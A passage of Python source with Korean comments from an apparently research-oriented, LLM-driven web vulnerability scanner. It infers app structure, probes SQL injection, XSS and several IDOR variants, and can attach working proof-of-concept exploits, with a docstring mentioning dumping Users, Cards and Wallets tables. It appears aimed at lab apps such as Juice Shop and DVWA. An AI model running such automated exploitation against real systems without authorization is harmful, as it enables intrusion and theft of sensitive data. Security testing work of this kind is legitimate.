    attach_exploit(+LLMPoCAdvisor) 를 돌린다 → ① 비표준 닫기 제안 + ② 민감 테이블/컬럼 선별로
    Users/Cards/Wallets 덤프까지. 확정은 센티넬 오라클(0 FP).
    """
    f.location.setdefault("kind", t.kind)
    if t.kind in ("json_body", "form_body") and getattr(t, "body_template", None):
        f.location.setdefault("body_template", t.body_template)
    try:
        from ..verify.exploit import attach_exploit
        attach_exploit(f, session=session, advisor=advisor, poc_fixed=poc_fixed)
        d = f.evidence.detail or {}
        if verbose and (d.get("grounded_exploit") or d.get("complete_poc")):
            print("    → 완성형 PoC 부착(UNION 추출/인증우회)")
        # 완성형(UNION/인증우회) 미부착 시: 실제로 깬 비표준 페이로드를 PoC 에 실어, generic
        # 폴백(payload_for 의 ' )대신 재현 충실도↑. payload_for 가 직접치환 kind 에서만 사용.
        if not (d.get("grounded_exploit") or d.get("complete_poc")):
            win = _winning_payload((d.get("llm_verdict") or {}).get("_sink", []))
            if win:
                f.evidence.detail["poc_payload"] = win
    except Exception as exc:  # noqa: BLE001
        if verbose:
            print(f"    [exploit 부착 실패] {str(exc)[:70]}")


# ── 구조 이해 층(LLM 적응) ──────────────────────────────────────────────────
# overfit 근본원인(사용자/포크 분석): 판정=코드(고정)·탐색=LLM(적응) 외에 **제3의 작업
# '구조 이해'(라우팅 path냐 query냐·엔드포인트 정체·객체참조 위치)를 고정 휴리스틱에 박음 →
# 새 앱 구조에 못 휘어 깨짐(XSS는 판정이 구조독립이라 생존, SQLi/IDOR는 구조의존 타게팅이라 붕괴).
# 처방: 구조 이해도 LLM(적응)이 추론하고 코드는 그 결과를 받아 측정/확정만. 하드코딩은 폴백.

# 라우팅 param 후보 — LLM 추론 실패 시 폴백(Mutillidae ?page=X, DVWA ?p=X 등)
_ROUTE_PARAMS = ("page", "do", "action", "module", "view", "route", "p", "cmd", "func", "m")

# 객체참조스러운 param 이름(폴백 IDOR 후보 판별) — id/uid/user/account/order/doc/소유자 류
_REF_RE = re.compile(
    r"^(id|[a-z]*_?id|[a-z]*id|uid|pid|oid|cid|gid|sid|user|username|userid|"
    r"account|acct|owner|member|customer|author|creator|uploader|assignee|"
    r"recipient|sender|doc|docid|file|fileid|order|orderid|invoice|ticket|"
    r"msg|message|note|record|row|key|ref|num|no)$", re.I)

_STRUCTURE_SYS = (
    "너는 웹 애플리케이션 '구조 분석가'다. 정찰로 수집된 URL·파라미터만 보고 앱 구조를 추론해 "
    "**JSON 한 개만** 답하라(설명·코드펜스·여는말 금지).\n"
    "- routing: 'query'=쿼리 파라미터로 페이지/기능을 고른다(…?page=foo, …?do=login). "
    "'path'=경로로 고른다(/rest/products, /user/7).\n"
    "- route_param: routing='query' 일 때 '어느 페이지냐'를 고르는 파라미터 이름 하나 "
    "(여러 URL에서 반복되며 값만 바뀌는 그 파라미터). path 면 null.\n"
    "- idor_ref_params: 남의 레코드를 가리킬 수 있는 '객체 참조' 파라미터 이름들 "
    "(id·uid·user·username·account·cid·order·doc·file 류). 라우팅·검색·표시용은 제외.\n"
    "- content_fields: 사용자가 자유 텍스트(HTML 가능)를 저장하고 그 값이 **다른 화면에 다시 "
    "표시**되는 '내용' 필드 이름들(comment·message·review·feedback·blog·post·title·body·"
    "description·note 류). 저장형 XSS 의 쓰기 필드 후보다. 인증·숫자·토큰·검색·라우팅 필드는 제외.\n"
    "- owner_fields: 쓰기 요청 본문이 담을 수 있는 '소유자/외래키' 필드 이름들 — 서버가 그 값을 "
    "레코드의 주인/참조로 신뢰할 만한 것(UserId·userId·ownerId·author·BasketId·accountId 류). "
    "**폼이 지금 안 보내더라도** 이 앱 맥락에서 서버가 신뢰할 법한 숨은 필드를 포함하라(위조 테스트 "
    "후보). 인증토큰·검색·라우팅·자유텍스트 필드는 제외.\n"
    'JSON 스키마: {"routing":"query|path","route_param":"<name>|null",'
    '"idor_ref_params":["..."],"content_fields":["..."],"owner_fields":["..."]}'
)


# 라우팅/검색/표시용 — 객체참조가 아님(쿼리-IDOR 후보에서 제외, 낭비 차단)
_NON_REF = {
    "q", "query", "search", "keyword", "term", "sort", "filter", "lang", "locale",
    "format", "output", "limit", "offset", "per_page", "perpage", "page", "view",
    "do", "action", "module", "route", "cmd", "func", "tab", "mode", "redirect",
}


def _parse_json_obj(text: str) -> dict:
    """LLM 텍스트에서 첫 {...} JSON 객체만 뽑아 파싱(코드펜스·잡설 제거)."""
    m = re.search(r"\{.*\}", text or "", re.S)
    if not m:
        raise ValueError("no json object")
    return json.loads(m.group(0))


def _seg_count(path: str) -> int:
    return len([s for s in path.split("/") if s and not s.startswith("{")])


def _verify_route_param(route_param: str | None, profile: Any) -> str | None:
    """코드 검증(LLM 추론→코드 확인): 실제 '경로 계층'이 풍부하면 경로 라우팅으로 보고 기각.

    신호 = 다중 세그먼트(≥2) distinct 경로 수. 주스숍(/rest/products/search·/rest/basket…)은
    REST 경로 계층이 풍부 → route_param(q 오분류) 기각(5/5 보호). Mutillidae 는 전부 /index.php
    (평탄) → route_param=page 인정. 7b 의 검색 param 오분류를 구조 신호로 교정.
    """
    if not route_param:
        return None
    paths: set[str] = set()
    try:
        for pg in profile.crawl.pages.values():
            paths.add(urlsplit(pg.url).path)
    except Exception:  # noqa: BLE001
        pass
    try:
        for ep in profile.network.api_endpoints():
            if ep.get("path"):
                paths.add(ep["path"])
    except Exception:  # noqa: BLE001
        pass
    multi = {p for p in paths if _seg_count(p) >= 2}   # 실제 경로 계층(REST 류)
    return None if len(multi) >= 3 else route_param


def _observed_query_keys(profile: Any) -> set[str]:
    """크롤된 모든 페이지의 쿼리 파라미터 이름 집합(환각 교정·폴백용)."""
    keys: set[str] = set()
    try:
        for pg in profile.crawl.pages.values():
            keys.update(pg.param_names or [])
    except Exception:  # noqa: BLE001
        pass
    return keys


def _observed_field_names(profile: Any) -> set[str]:
    """관측된 모든 입력점의 param/필드 이름(쓰기 필드 검증용 — 쿼리·본문·폼 전부)."""
    names: set[str] = set()
    for ip in (getattr(profile, "input_points", []) or []):
        p = getattr(ip, "param", "") or ""
        if p:
            names.add(p)
        for k in (getattr(ip, "body_example", None) or {}):
            names.add(str(k))
    return names


def _structure_fallback(profile: Any) -> dict:
    """LLM 불가/실패 시 결정론 폴백 — 하드코딩 라우팅 param + 이름 휴리스틱."""
    keys = _observed_query_keys(profile)
    route_param = next((rp for rp in _ROUTE_PARAMS if rp in keys), None)
    from ..recon.write_surface import _SPEC_OWNERS, _is_content_field
    return {
        "routing": "query" if route_param else "path",
        "route_param": route_param,
        "idor_ref_params": sorted(k for k in keys if _REF_RE.match(k)),
        "content_fields": sorted(n for n in _observed_field_names(profile)
                                 if _is_content_field(n)),
        "owner_fields": list(_SPEC_OWNERS),   # 결정론 폴백 = 관례 owner 필드명(LLM 실패 시)
        "source": "fallback",
    }


def _infer_structure(profile: Any, model: str, verbose: bool = False) -> dict:
    """LLM 구조 분석기 — 관측 URL/param 으로 routing·route_param·idor_ref_params 추론.

    구조 이해는 앱마다 다른 의미론적 작업 → LLM(적응). 코드는 결과를 '관측된 쿼리키'로
    검증(환각 교정)하고 라우팅/IDOR 타게팅에 쓴다. 실패하면 결정론 폴백.
    """
    fb = _structure_fallback(profile)
    urls: list[str] = []
    try:
        for pg in profile.crawl.pages.values():
            if pg.url and pg.url not in urls:
                urls.append(pg.url)
    except Exception:  # noqa: BLE001
        pass
    ip_lines = [f"{getattr(ip,'kind','')} {getattr(ip,'method','')} "
                f"{getattr(ip,'location','')} param={getattr(ip,'param','')}"
                for ip in (getattr(profile, "input_points", []) or [])[:40]]
    evidence = ("관측된 페이지 URL:\n" + "\n".join(urls[:40])
                + "\n\n관측된 입력점:\n" + "\n".join(ip_lines[:40]))
    keys = _observed_query_keys(profile)
    try:
        raw = _mk_llm(model).generate(evidence, system=_STRUCTURE_SYS)
        data = _parse_json_obj(raw)
        routing = data.get("routing") if data.get("routing") in ("query", "path") else fb["routing"]
        rp = data.get("route_param")
        rp = None if rp in (None, "", "null", "none") else str(rp)
        # 환각 교정: route_param 은 실제 관측된 쿼리키여야 함(아니면 폴백)
        if rp and keys and rp not in keys:
            rp = fb["route_param"]
        idor = [str(x) for x in (data.get("idor_ref_params") or []) if x]
        # content_fields(저장형 XSS 쓰기 후보): LLM 추론 → 코드 검증(관측된 필드명만 유지, 환각 차단).
        cfields = [str(x) for x in (data.get("content_fields") or []) if x]
        obs = _observed_field_names(profile)
        if obs:
            verified_cf = [c for c in cfields if c in obs]
        else:
            verified_cf = cfields
        # 폴백(정규식)도 합쳐 리콜↑ — 둘 다 '관측된 필드'라 과대제안 안전(없는 쓰기면 타깃 0)
        merged_cf = list(dict.fromkeys(verified_cf + fb["content_fields"]))
        # owner_fields(위조 후보): 숨은 소유 필드라 관측 검증 불가 → 이름 위생만(환각 노이즈 차단),
        # 확정은 BodyIDORDetector 의 리드백 귀속(과대제안 안전). 폴백(_SPEC_OWNERS)과 병합.
        ownerf = [str(x) for x in (data.get("owner_fields") or []) if x
                  and re.fullmatch(r"[A-Za-z_][A-Za-z0-9_]{0,39}", str(x))]
        merged_owner = list(dict.fromkeys(ownerf + fb["owner_fields"]))
        struct = {"routing": routing, "route_param": rp,
                  "idor_ref_params": idor[:10], "content_fields": merged_cf[:10],
                  "owner_fields": merged_owner[:12], "source": "llm"}
    except Exception as exc:  # noqa: BLE001
        if verbose:
            print(f"    [구조분석기 LLM 실패→폴백] {str(exc)[:70]}")
        struct = fb
    # 코드 검증: route_param 은 단일 경로 지배(쿼리 라우팅)일 때만 — 경로 라우팅 앱 오분류 차단
    struct["route_param"] = _verify_route_param(struct.get("route_param"), profile)
    struct["routing"] = "query" if struct["route_param"] else "path"
    # IDOR 후보: 폴백(이름 휴리스틱) 합쳐 리콜↑, 라우팅/검색/표시 param·route_param 은 제외(낭비 차단)
    merged = list(dict.fromkeys((struct.get("idor_ref_params") or []) + fb["idor_ref_params"]))
    rp_lo = (struct["route_param"] or "").lower()
    struct["idor_ref_params"] = [p for p in merged
                                 if p.lower() not in _NON_REF and p.lower() != rp_lo]
    if verbose:
        print(f"[구조분석기({struct['source']})] routing={struct['routing']} "
              f"route_param={struct['route_param']} idor_ref={struct['idor_ref_params'][:6]} "
              f"content_fields={(struct.get('content_fields') or [])[:6]}")
    return struct


def _source_page_url(ip: Any) -> str | None:
    """InputPoint.source('page:<url> …')에서 발견 페이지 URL(라우팅 컨텍스트 포함) 추출."""
    src = getattr(ip, "source", "") or ""
    if src.startswith("page:"):
        return src[len("page:"):].split(" ")[0].strip() or None
    return None


def _target_with_context(ip: Any, base_url: str) -> Any:
    """target_from_input_point + '라우팅 컨텍스트 복원'(구조 이해를 타깃 구성에 반영).

    recon 이 location 에서 떼어낸 원래 페이지의 라우팅 쿼리(?page=login.php 등)를 target URL 에
    되살린다 — Mutillidae 등 쿼리라우팅 앱에서 폼 POST/쿼리 주입이 올바른 핸들러에 도달하게.
    발견페이지(ip.source)에 비-프래그먼트 쿼리가 있을 때만 작동 → 주스숍(SPA/api_param) 무영향.
    """
    t = target_from_input_point(ip, base_url)
    if t is None:
        return None
    page_url = _source_page_url(ip)
    if not page_url:
        return t
    pu = urlsplit(page_url)
    ctx = [(k, v) for k, v in parse_qsl(pu.query, keep_blank_values=True) if k != ip.param]
    if not ctx:
        return t                                  # 라우팅 컨텍스트 없음 → 그대로(주스숍 등)
    tp = urlsplit(t.url)
    tq = dict(parse_qsl(tp.query, keep_blank_values=True))
    for k, v in ctx:                              # 기존 target 값 우선, 라우팅 컨텍스트만 보충
        tq.setdefault(k, v)
    t.url = urlunsplit((tp.scheme or pu.scheme, tp.netloc or pu.netloc, tp.path,
                        urlencode(tq), tp.fragment))
    return t


def _route_candidates(route_param: str | None) -> list:
    """엔드포인트/패밀리 키 계산 시 검사할 라우팅 param 순서 — 추론값 우선 + 하드코딩 폴백."""
    rest = [rp for rp in _ROUTE_PARAMS if rp != route_param]
    return ([route_param] if route_param else []) + rest


def _endpoint_key(url: str, route_param: str | None = None) -> str:
    """엔드포인트 식별 키 — path + 라우팅 파라미터. 쿼리라우팅 앱에서 /index.php 붕괴 방지.

    route_param(LLM 추론) 우선, 없으면 하드코딩 후보. 경로 라우팅(/rest/X)엔 라우팅 param 이
    없으니 path 그대로(주스숍 동작 불변).
    """
    p = urlsplit(url)
    q = dict(parse_qsl(p.query, keep_blank_values=True))
    for rp in _route_candidates(route_param):
        if rp and q.get(rp):
            return f"{p.path}?{rp}={q[rp]}"
    return p.path


def _family(url: str, route_param: str | None = None) -> str:
    """교차전파 클러스터 단위. 쿼리라우팅이면 페이지별(라우팅 포함), 아니면 경로 앞 2세그먼트."""
    p = urlsplit(url)
    q = dict(parse_qsl(p.query, keep_blank_values=True))
    for rp in _route_candidates(route_param):
        if rp and q.get(rp):
            return f"{p.path}?{rp}={q[rp]}"
    segs = [s for s in p.path.split("/") if s and not s.startswith("{")]
    return "/" + "/".join(segs[:2]) if segs else url


def _winning_payload(sink: list) -> str | None:
    """DIG sink 에서 atom 을 발동시킨 '비표준' payload(value) — db_error 낸 특수문자 포함 값."""
    for o in sink:
        if o.get("db_error") and _SQLI_SPECIAL.search(str(o.get("value", ""))):
            return str(o.get("value"))
    return None


def _session_cookies(session: Any) -> dict:
    """탐지 브라우저 세션의 쿠키(로그인-게이트 앱에서 SQLi 프로브가 보호 페이지에 도달하도록)."""
    try:
        return {c["name"]: c["value"] for c in session.driver.get_cookies()} if session else {}
    except Exception:  # noqa: BLE001
        return {}


def _probe_sqli(t: Any, values: list, cookies: dict | None = None) -> list:
    """대상 t 에 주어진 값들을 sql_probe 로 쏴 관측 sink 생성(교차전파 결정론 재검사용)."""
    reg = build_sqli_tools(target=t, cookies=cookies)
    sink: list = []
    for v in values:
        try:
            r = reg.call("sql_probe", {"value": v})
        except Exception:  # noqa: BLE001
            continue
        if isinstance(r, dict) and "error" not in r:
            sink.append({"tool": "sql_probe", **r})
    return sink


def _sqli_cluster_scan(sqli_q: list, session: Any, model: str, advisor: Any,
                       poc_fixed: bool, run_exploit: bool, dig_quota: list,
                       use_detector: bool, verbose: bool,
                       route_param: str | None = None) -> list[Finding]:
    """SQLi 하이브리드: 완결성(전 엔드포인트 탐지기/판정) + 음성 클러스터당 DIG 1회 + 교차전파.

    - 완결성: 모든 distinct 엔드포인트에 탐지기(결정론). 양성 확정 + ②추출.
    - 음성은 '패밀리' 클러스터로 묶고, 클러스터당 7b DIG 는 **대표 1곳만**(비용↓).
    - 교차전파: 대표가 발동시킨 비표준 payload 를 같은 클러스터 siblings 에 **결정론 재검사**(atom).
    """
    out: list[Finding] = []
    negatives: list = []
    ck = _session_cookies(session)   # 인증 세션 쿠키(로그인-게이트 앱 보호 페이지 도달용)

    # 1) 완결성 — 전 엔드포인트 탐지기(결정론)
    for _s, ip, t in sqli_q:
        if verbose:
            print(f"\n=== [SQLi {ip.location} param={t.param} ({t.kind})] ===")
        if _LLM_PROBE:   # 고정 배터리 없이 LLM 이 프로브 자가생성 → 코드 백스톱 판정
            raw_lp = build_sqli_tools(target=t, cookies=ck)
            goal = f"주입 지점 {t.url} [{t.param}] 이 SQL Injection 에 취약한지 판정하라."
            v = _dig_expert("sqli", raw_lp, _SQLI_EXPLORE, goal, model, _LLM_PROBE_STEPS,
                            verbose, seed=False, time_limit_s=_LLM_PROBE_TIME_S)
            if v["vulnerable"]:
                if verbose:
                    print(f"    [LLM-probe] 취약 ({v.get('signal')}) [{v.get('source')}]")
                f = _llm_finding("sqli", t.url, t.method, t.param, v)
                out.append(f)
                if run_exploit:
                    _attach_sqli_exploit(f, t, session, advisor, poc_fixed, verbose)
            else:
                _record_near_miss("sqli", v, t.url, t.method, t.param, model, verbose)
                if verbose:
                    print("    [LLM-probe] 아님")
            continue
        if _SCAFFOLD_ONLY and _JUDGE_MODE != "atom":   # 탐지기 스킵 → scaffold 1차 판정
            raw_sc = build_sqli_tools(target=t, cookies=ck)
            jv = _llm_rejudge_positive("sqli", raw_sc, model, verbose, default_on_empty=False)
            if jv.get("vulnerable"):
                if verbose:
                    print(f"    [scaffold-only] 취약 ({jv.get('signal')}) [{jv.get('source')}]")
                f = _llm_finding("sqli", t.url, t.method, t.param, jv)
                out.append(f)
                if run_exploit:
                    _attach_sqli_exploit(f, t, session, advisor, poc_fixed, verbose)
            else:
                _record_near_miss("sqli", jv, t.url, t.method, t.param, model, verbose)
                if verbose:
                    print("    [scaffold-only] 아님")
            continue
        det = []
        if use_detector:
            try:
                det = SQLiDetector().run(session, t) or []
            except Exception:  # noqa: BLE001
                det = []
        if det:
            keep = True
            if _JUDGE_POSITIVES and _JUDGE_MODE != "atom":   # 연구: 양성도 LLM 재판정
                raw_pos = build_sqli_tools(target=t, cookies=ck)
                jv = _llm_rejudge_positive("sqli", raw_pos, model, verbose)
                keep = bool(jv.get("vulnerable"))
                if verbose:
                    print(f"    탐지기 양성({det[0].signal}) {'+ LLM 유지' if keep else '→ LLM 재판정=아님 드롭'}"
                          f" [{jv['source']}]")
            if not keep:
                continue                              # LLM 오음성(측정 대상) — out 에 안 넣음
            if verbose and not _JUDGE_POSITIVES:
                print(f"    탐지기 양성 → 확정 ({det[0].signal})")
            out.extend(det)
            if run_exploit:
                for f in det:
                    _attach_sqli_exploit(f, t, session, advisor, poc_fixed, verbose)
        else:
            negatives.append((ip, t))

    # 2) 음성 → 패밀리 클러스터링
    clusters: dict = {}
    for ip, t in negatives:
        clusters.setdefault(_family(t.url, route_param), []).append((ip, t))

    # 3) 클러스터당 DIG(대표 1회) + 교차전파
    prompt = _SQLI_DIG if use_detector else _SQLI_RAW
    for fam, members in clusters.items():
        if dig_quota[0] <= 0:
            break
        rep_ip, rep_t = members[0]
        dig_quota[0] -= 1
        if verbose:
            print(f"\n=== [SQLi 클러스터 {fam}] DIG 대표={rep_ip.location} "
                  f"(siblings {len(members) - 1}) ===")
        raw = build_sqli_tools(target=rep_t, cookies=ck)
        goal = f"주입 지점 {rep_t.url} [{rep_t.param}] 이 SQL Injection 에 취약한지 판정하라."
        v = _dig_expert("sqli", raw, prompt, goal, model, 8, verbose, seed=True)
        if v["vulnerable"]:
            if verbose:
                print(f"    대표 판정: 취약 ({v['signal']})")
            f = _llm_finding("sqli", rep_t.url, rep_t.method, rep_t.param, v)
            out.append(f)
            if run_exploit:
                _attach_sqli_exploit(f, rep_t, session, advisor, poc_fixed, verbose)
        # 교차전파: 대표가 발동시킨 비표준 payload → siblings 결정론 재검사(atom)
        wp = _winning_payload(v.get("_sink", []))
        if wp and len(members) > 1:
            if verbose:
                print(f"    ↻ 교차전파 payload={wp!r} → siblings {len(members) - 1}")
            for sib_ip, sib_t in members[1:]:
                sig, reason = _atom_check("sqli", _probe_sqli(sib_t, ["1", wp], cookies=ck))
                if sig:
                    if verbose:
                        print(f"      ↻ {sib_ip.location}: 취약 ({sig})")
                    fv = {"vulnerable": True, "signal": sig, "reason": reason,
                          "source": "atom-crosspollinate"}
                    f = _llm_finding("sqli", sib_t.url, sib_t.method, sib_t.param, fv)
                    out.append(f)
                    if run_exploit:
                        _attach_sqli_exploit(f, sib_t, session, advisor, poc_fixed, verbose)
    return out


def run_multiagent_scan(profile: Any, base_url: str, model: str = "qwen2.5:7b",
                        session: Any = None, auth: list | None = None,
                        max_targets: int = 12, verbose: bool = True,
                        use_detector: bool = True, advisor: Any = None,
                        poc_fixed: bool = True, run_exploit: bool = True,
                        judge_mode: str = "llm_scaffold",
                        judge_positives: bool = False,
                        scaffold_only: bool = True,
                        atom_gate: bool = False,
                        llm_probe: bool = False,
                        agent_confirm: bool = False,
                        single_agent: bool = False,
                        single_agent_lead: str = "sqli",
                        admin: Any = None,
                        allow_writes: bool = True,
                        orchestrated: bool = False,
                        self_consistency_n: int | None = None) -> list[Finding]:
    """취약점별 전문가 멀티에이전트 → Finding 목록.

    orchestrated=True(실험): 고정 for-loop 대신 LLM 오케스트레이터 + 공유 블랙보드가 전문가
    디스패치 순서·교차 후속을 조율한다('멀티에이전트 줄기'). 판정 리프는 baseline 과 동일하게
    유지한다(기본 llm_probe=True: SQLi/XSS=scaffold LLM N=3 투표+코드 수치가드, IDOR=atom 결정론).
    **드레인(편법) 없음** — 오케스트레이터가 안 돌린 과제는 미처리로 남겨 LLM 조율
    커버리지를 정직하게 측정한다. 기본 OFF — baseline A/B 용.

    완결성(#1): 노이즈 제외한 **모든 distinct testable 엔드포인트**에 탐지기(결정론)를 돌린다
    — 드롭 없음(툴박스 커버리지처럼). 비싼 7b 적응 탐색(음성 longtail)만 dig_quota 로 캡.
    흐름 기반 body-IDOR 는 별도 1패스(#6). 7b 는 '판정자' 아닌 '오케스트레이터'.

    use_detector=False(날것 A/B): 탐지기 없이 7b 가 시드+강한규칙으로 모든 엔드포인트 직접 판정
    (사용자 가설 "완결성+강한지침이면 탐지기 불필요?" 검증용). body-IDOR 패스는 양쪽 동일.

    scaffold_only=True: 탐지기(결정론) 없이 scaffold(증거카드+N=3 투표)가 SQLi/XSS 1차 판정
    (가설 "scaffold 만으로도 탐지기급?"). mt_raw 와 달리 코드가 증거카드는 계산. IDOR 는 결정론 유지.
    """
    set_self_consistency_n(self_consistency_n)  # ablation(E2): --self-consistency-n → 전역 N (위임 전에 설정)
    if orchestrated:   # 실험: LLM 오케스트레이터 + 블랙보드 경로로 위임(판정 리프·완결성은 동일)
        from .orchestrated import run_orchestrated_scan
        return run_orchestrated_scan(
            profile, base_url, model=model, session=session, auth=auth,
            max_targets=max_targets, verbose=verbose, use_detector=use_detector,
            advisor=advisor, poc_fixed=poc_fixed, run_exploit=run_exploit,
            judge_mode=judge_mode, judge_positives=judge_positives,
            scaffold_only=scaffold_only, atom_gate=atom_gate, llm_probe=llm_probe,
            agent_confirm=agent_confirm, single_agent=single_agent,
            single_agent_lead=single_agent_lead,
            admin=admin, allow_writes=allow_writes)
    auth = auth or []
    set_judge_mode(judge_mode, judge_positives, scaffold_only, atom_gate, llm_probe,
                   agent_confirm, single_agent, single_agent_lead)   # 판정층: llm_scaffold 기본
    if verbose:
        _jd = {"atom": "결정론 심볼릭(선택형 기준점)", "llm": "7b conclude 나이브",
               "llm_verify": "자기일관성+적대검증(순수 LLM)",
               "llm_hybrid": "자기일관성+적대검증(정성신호만)",
               "llm_scaffold": "코드 증거카드 + LLM N=3 판정(기본)"}.get(judge_mode, judge_mode)
        _jp = " + 탐지기 양성도 LLM 재판정(연구)" if judge_positives and judge_mode != "atom" else ""
        _so = " + 탐지기 스킵·scaffold 1차판정(SQLi/XSS, 기본)" \
            if scaffold_only and judge_mode != "atom" else ""
        _ag = " + atom 게이트 ON(결정적 신호는 LLM 없이 확정)" \
            if atom_gate and judge_mode == "llm_scaffold" else " + 순수 scaffold(executed 포함 전부 LLM 투표)" \
            if judge_mode == "llm_scaffold" else ""
        print(f"    [판정층] judge_mode={judge_mode} — {_jd}{_jp}{_so}{_ag}")
    findings: list[Finding] = []
    global _NEAR_MISSES
    _NEAR_MISSES = []                 # near-miss(의심·검토 필요) 티어 리셋 — get_last_near_misses() 로 회수
    ips = [ip for ip in (getattr(profile, "input_points", []) or []) if not _is_noise(ip)]

    # 구조 이해(LLM 적응): 라우팅 param·객체참조 param 추론 → 엔드포인트 키/IDOR 타게팅에 사용
    struct = _infer_structure(profile, model, verbose)
    route_param = struct.get("route_param")

    sqli_q: list = []
    xss_q: list = []
    for ip in ips:
        hint = getattr(ip, "vuln_hint", []) or []
        t = _target_with_context(ip, base_url)   # 라우팅 컨텍스트 복원(쿼리라우팅 앱 핸들러 도달)
        if t is None:
            continue
        if "sqli" in hint and t.kind in ("query", "json_body", "form_body"):
            sqli_q.append((_priority(ip, t), ip, t))
        # XSS 전문가 채널: 쿼리·PHP_SELF 경로 + 비-query 반사 채널(헤더·쿠키). 실행 오라클은
        # 채널 무관(페이로드가 헤더/쿠키로 들어와도 페이지 로드 후 window 마커만 봄) → 0-FP 유지.
        if "xss" in hint and (t.kind in ("query", "path_self", "header", "cookie")
                              or _form_xss_dispatch_ok(ip, t)):
            xss_q.append((_priority(ip, t), ip, t))
    sqli_q = _dedup_by_endpoint(sqli_q, route_param)   # distinct 엔드포인트 — 전부 돈다(드롭 아님)
    xss_q = _dedup_by_endpoint(xss_q, route_param)

    # DIG 폴백 은퇴(2026-11-19): '탐지기 음성 → 캡된 7b 적응 dig' 는 공식 비활성(quota=0).
    # 근거: ①기본(scaffold-only)·llm-probe 모드에선 SQLi/XSS 가 판정 후 return 해 **원래 도달도 못 함**
    # (dig_quota 死문자) ②dig 가 쫓던 비표준 탈출/닫기는 이미 표준 xss_oracle 배터리·_*_EXPLORE 프롬프트에
    # 흡수됨 ③과거 dig 성공사례(검색 SQLi '))) 는 이제 llm-probe 가 안정 재현. **mt-raw·llm-probe 는
    # _dig_expert 를 직접 호출**(이 quota 경로 밖)이라 영향 없음 — 폴백만 끈다. (물리적 코드 정리는 후속.)
    dig_quota = [0]
    dig0 = dig_quota[0]

    # --- SQLi: 하이브리드(완결성 + 패밀리 클러스터 DIG 1회 + 교차전파) ---
    findings.extend(_sqli_cluster_scan(
        sqli_q, session, model, advisor, poc_fixed, run_exploit,
        dig_quota, use_detector, verbose, route_param))

    # --- XSS: 모든 distinct 엔드포인트 (브라우저 필요) ---
    if session is not None:
        for _s, ip, t in xss_q:
            if verbose:
                print(f"\n=== [XSS 전문가] {ip.location} param={t.param} ===")
            raw = build_xss_tools(session, target=t)
            goal = f"반영 지점 {t.url} [{t.param}] 이 XSS 에 취약한지 판정하라."
            fx = _run_expert(
                "xss", lambda t=t: XSSDetector().run(session, t), raw, _XSS_DIG, goal,
                t.url, _target_method(t), t.param, model, 6, dig_quota, verbose,
                use_detector=use_detector, raw_prompt=_XSS_RAW, kind=getattr(t, "kind", ""))
            _attach_xss_poc(fx, t)       # executed XSS 에 완성형 PoC(브라우저 URL+무기화) 부착
            findings.extend(fx)

        # 저장형 XSS(쓰기지점→조회뷰 실행) — 반사형 루프가 못 보는 흐름 공격면(결정론 0-FP 1패스)
        # allow_writes=False 면 저장형·body-IDOR·HPP·수직쓰기 등 **상태를 바꾸는 패스를 전부 스킵**한다.
        # (비로컬/공유 타깃 보호: 생성형 쓰기가 정리 불가능한 잔존물로 서버를 오염/파괴한 사고 방지.
        #  탐지기가 레코드를 삭제하지 못하는 앱—예: 주스숍 제품 DELETE 는 admin 전용—에서도 안전.)
        if not allow_writes and verbose:
            print("    [쓰기 보호] allow_writes=False → 저장형XSS·body-IDOR·HPP·수직쓰기 패스 스킵 "
                  "(비로컬/공유 타깃 데이터 손상 방지; --allow-remote-writes 로 opt-in)")
        sx = _stored_xss_pass(profile, base_url, session, auth, verbose,
                              content_fields=struct.get("content_fields")) if allow_writes else []
        if sx:
            if verbose:
                print(f"    [저장형XSS 1패스] +{len(sx)}건")
            findings.extend(sx)

    # --- IDOR: 모든 distinct path_id 엔드포인트 + 2계정 ---
    if len(auth) >= 2:
        attacker, victim = auth[0], auth[1]
        seen: set = set()
        for ip in ips:
            if getattr(ip, "kind", "") != "path_id":
                continue
            loc = ip.location or ""
            if "{id}" not in loc or loc in seen:
                continue
            seen.add(loc)
            tpl = _abs(base_url, loc)
            vurl = tpl.replace("{id}", getattr(victim, "owned_id", "") or "")
            ourl = tpl.replace("{id}", getattr(attacker, "owned_id", "") or "")
            if verbose:
                print(f"\n=== [IDOR 전문가] {loc} (피해자 id={getattr(victim,'owned_id','')}) ===")
            raw = _idor_raw_tools(vurl, attacker, victim, owner_url=ourl)
            goal = f"피해자 객체 {vurl} 의 접근통제(IDOR) 취약 여부를 판정하라."
            findings.extend(_run_expert(
                "idor", lambda tpl=tpl: IDORDetector().run(
                    None, build_idor_target(tpl, attacker, victim, param="id")),
                raw, _IDOR_DIG, goal, vurl, "GET", "id", model, 5, dig_quota, verbose,
                use_detector=use_detector, raw_prompt=_IDOR_RAW))

        # 쿼리 기반 IDOR(…?username=X, …?account=7) — 구조분석기 idor_ref_params 기반
        # (path_id 가정 밖. 관측된 쿼리키에만 적용 → 환각 안전, 라우팅 컨텍스트 보존)
        qf = _query_idor_pass(profile, attacker, victim, struct.get("idor_ref_params") or [],
                              model, dig_quota, verbose)
        if qf:
            if verbose:
                print(f"    [쿼리 IDOR] +{len(qf)}건")
            findings.extend(qf)

        # #6 흐름 기반 body-IDOR(Forged Review 등) — 입력점에 안 묶임 → 별도 1패스
        # owner_fields: LLM 구조분석가가 제안한 '숨은 소유 필드' 후보(관례명 폴백과 병합) → 추정 위조.
        bf = _body_idor_pass(profile, base_url, auth, verbose,
                             spec_owners=struct.get("owner_fields")) if allow_writes else []
        if bf:
            if verbose:
                print(f"    [body-IDOR 1패스] +{len(bf)}건")
            findings.extend(bf)

        # HPP 쓰기 IDOR(Manipulate Basket 류) — 입력점에 안 묶임 → 별도 결정론 1패스
        pp = _param_pollution_pass(profile, base_url, auth, verbose) if allow_writes else []
        if pp:
            if verbose:
                print(f"    [HPP 쓰기IDOR 1패스] +{len(pp)}건")
            findings.extend(pp)

    # 수직 IDOR(권한상승) — admin 계정(권한 오라클)이 있을 때만. 저권한 1계정으로도 가능.
    # 관리자 인증 recon(브라우저 재크롤)은 비싸므로 1회만 돌려 읽기·쓰기 패스가 공유한다.
    if admin is not None and auth:
        admin_urls: list = []
        try:
            from ..recon.authed_recon import admin_recon_endpoints
            scope = getattr(profile, "scope_host", "") or None
            admin_urls = admin_recon_endpoints(base_url, admin, scope_host=scope, verbose=verbose)
        except Exception as exc:  # noqa: BLE001 - 관리자 recon 실패가 수직 패스를 막지 않도록
            if verbose:
                print(f"    [수직IDOR] 관리자 recon 생략: {str(exc)[:80]}")
        vf = _vertical_idor_pass(profile, base_url, auth, admin, verbose, admin_urls=admin_urls)
        if vf:
            if verbose:
